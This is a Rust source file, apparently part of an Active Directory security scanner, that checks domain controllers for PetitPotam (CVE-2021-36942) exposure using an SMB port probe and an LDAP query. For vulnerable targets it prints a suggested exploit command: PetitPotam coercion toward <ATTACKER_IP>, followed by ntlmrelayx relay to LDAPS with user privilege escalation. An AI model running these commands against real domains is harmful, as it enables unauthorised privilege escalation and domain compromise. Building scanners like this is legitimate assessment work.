use super::*;

/// PetitPotam (CVE-2021-36942): EFS RPC coercion via MS-EFSRPC.
/// If unauthenticated EFS RPC is reachable (port 135/445), coercion attacks are possible.
/// Patched: July 2021 KB5004945, but coercion via authenticated EFS still possible.
pub(super) async fn check_petitpotam(ctx: &mut CveCheckContext<'_>) -> CveFinding {
    // EFS uses RPC over port 135 or SMB pipe \pipe\efsrpc
    // We detect by checking if SMB is open + DC is not 2022
    let smb_open = tokio::time::timeout(
        Duration::from_secs(2),
        TcpStream::connect(format!("{}:{}", ctx.dc, ctx.smb_port)),
    )
    .await
    .map(|r| r.is_ok())
    .unwrap_or(false);

    let entries = ctx
        .ldap
        .search(
            "(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=532480))",
            vec!["operatingSystem"],
        )
        .await
        .unwrap_or_default();

    // Server 2022 has EFS RPC authentication enforced by default
    let all_2022 = !entries.is_empty()
        && entries.iter().all(|e| {
            attr_first(e, "operatingSystem")
                .map(|os| os.contains("2022"))
                .unwrap_or(false)
        });

    let vuln = smb_open && !all_2022;
    CveFinding {
        cve: "CVE-2021-36942",
        name: "PetitPotam (MS-EFSRPC coercion)",
        severity: "HIGH",
        potentially_vulnerable: vuln,
        note: if vuln {
            "EFS RPC reachable - authenticated coercion possible, may relay to LDAP/ADCS".into()
        } else {
            "EFS coercion: not reachable or DC is Server 2022".into()
        },
        exploit_cmd: if vuln {
            Some(format!(
                "PetitPotam.py -d {domain} -u user -p pass <ATTACKER_IP> {dc}\n\
             # Then relay with ntlmrelayx -t ldaps://{dc} --escalate-user lowpriv",
                domain = ctx.domain,
                dc = ctx.dc
            ))
        } else {
            None
        },
        confidence: "POSSIBLE",
    }
}
